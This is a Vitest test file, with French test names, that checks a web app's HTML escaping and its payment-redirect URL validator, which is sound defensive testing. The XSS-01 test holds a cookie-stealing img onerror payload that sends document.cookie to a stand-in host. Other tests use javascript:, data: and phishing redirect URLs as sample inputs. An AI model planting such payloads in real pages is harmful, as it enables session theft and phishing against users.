import { describe, it, expect, afterEach } from "vitest"
import { escapeHtml, isSafeExternalPaymentUrl } from "@/lib/security"

describe("SÉCURITÉ : Neutralisation XSS (escapeHtml) & Validation des redirections de paiement", () => {
  const originalEnv = process.env.NODE_ENV

  afterEach(() => {
    ;(process.env as Record<string, string | undefined>).NODE_ENV = originalEnv
  })

  it("XSS-01 : escapeHtml neutralise toute balise HTML / payload XSS dans les champs de facture", () => {
    const maliciousName = `<img src=x onerror="fetch('https://evil.tld/?c='+document.cookie)">`
    const escaped = escapeHtml(maliciousName)

    expect(escaped).not.toContain("<")
    expect(escaped).not.toContain(">")
    expect(escaped).not.toContain('"')
    expect(escaped).toBe(
      "&lt;img src=x onerror=&quot;fetch(&#39;https://evil.tld/?c=&#39;+document.cookie)&quot;&gt;",
    )
  })

  it("XSS-02 : escapeHtml gère proprement null, undefined et les caractères spéciaux", () => {
    expect(escapeHtml(null)).toBe("")
    expect(escapeHtml(undefined)).toBe("")
    expect(escapeHtml("A & B `test`")).toBe("A &amp; B &#96;test&#96;")
  })

  it("REDIR-01 : isSafeExternalPaymentUrl autorise uniquement HTTPS (et rejette javascript:, data:, http: externe)", () => {
    ;(process.env as Record<string, string | undefined>).NODE_ENV = "production"

    expect(
      isSafeExternalPaymentUrl("https://process.fedapay.com/eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9"),
    ).toBe(true)

    expect(isSafeExternalPaymentUrl("javascript:alert(1)")).toBe(false)
    expect(isSafeExternalPaymentUrl("JAVASCRIPT:alert(document.domain)")).toBe(false)
    expect(isSafeExternalPaymentUrl("data:text/html,<script>alert(1)</script>")).toBe(false)
    expect(isSafeExternalPaymentUrl("vbscript:msgbox(1)")).toBe(false)
    expect(isSafeExternalPaymentUrl("http://checkout.fedapay.com/pay")).toBe(false)
    expect(isSafeExternalPaymentUrl("http://127.0.0.1:8000/pay")).toBe(false)
    expect(isSafeExternalPaymentUrl("//evil.tld/phish")).toBe(false)
    expect(isSafeExternalPaymentUrl("")).toBe(false)
    expect(isSafeExternalPaymentUrl(null)).toBe(false)
  })

  it("REDIR-02 : isSafeExternalPaymentUrl autorise localhost HTTP uniquement hors production", () => {
    ;(process.env as Record<string, string | undefined>).NODE_ENV = "development"

    expect(isSafeExternalPaymentUrl("http://localhost:8000/pay")).toBe(true)
    expect(isSafeExternalPaymentUrl("http://127.0.0.1:8000/pay")).toBe(true)
    expect(isSafeExternalPaymentUrl("http://evil.tld/pay")).toBe(false)
  })
})
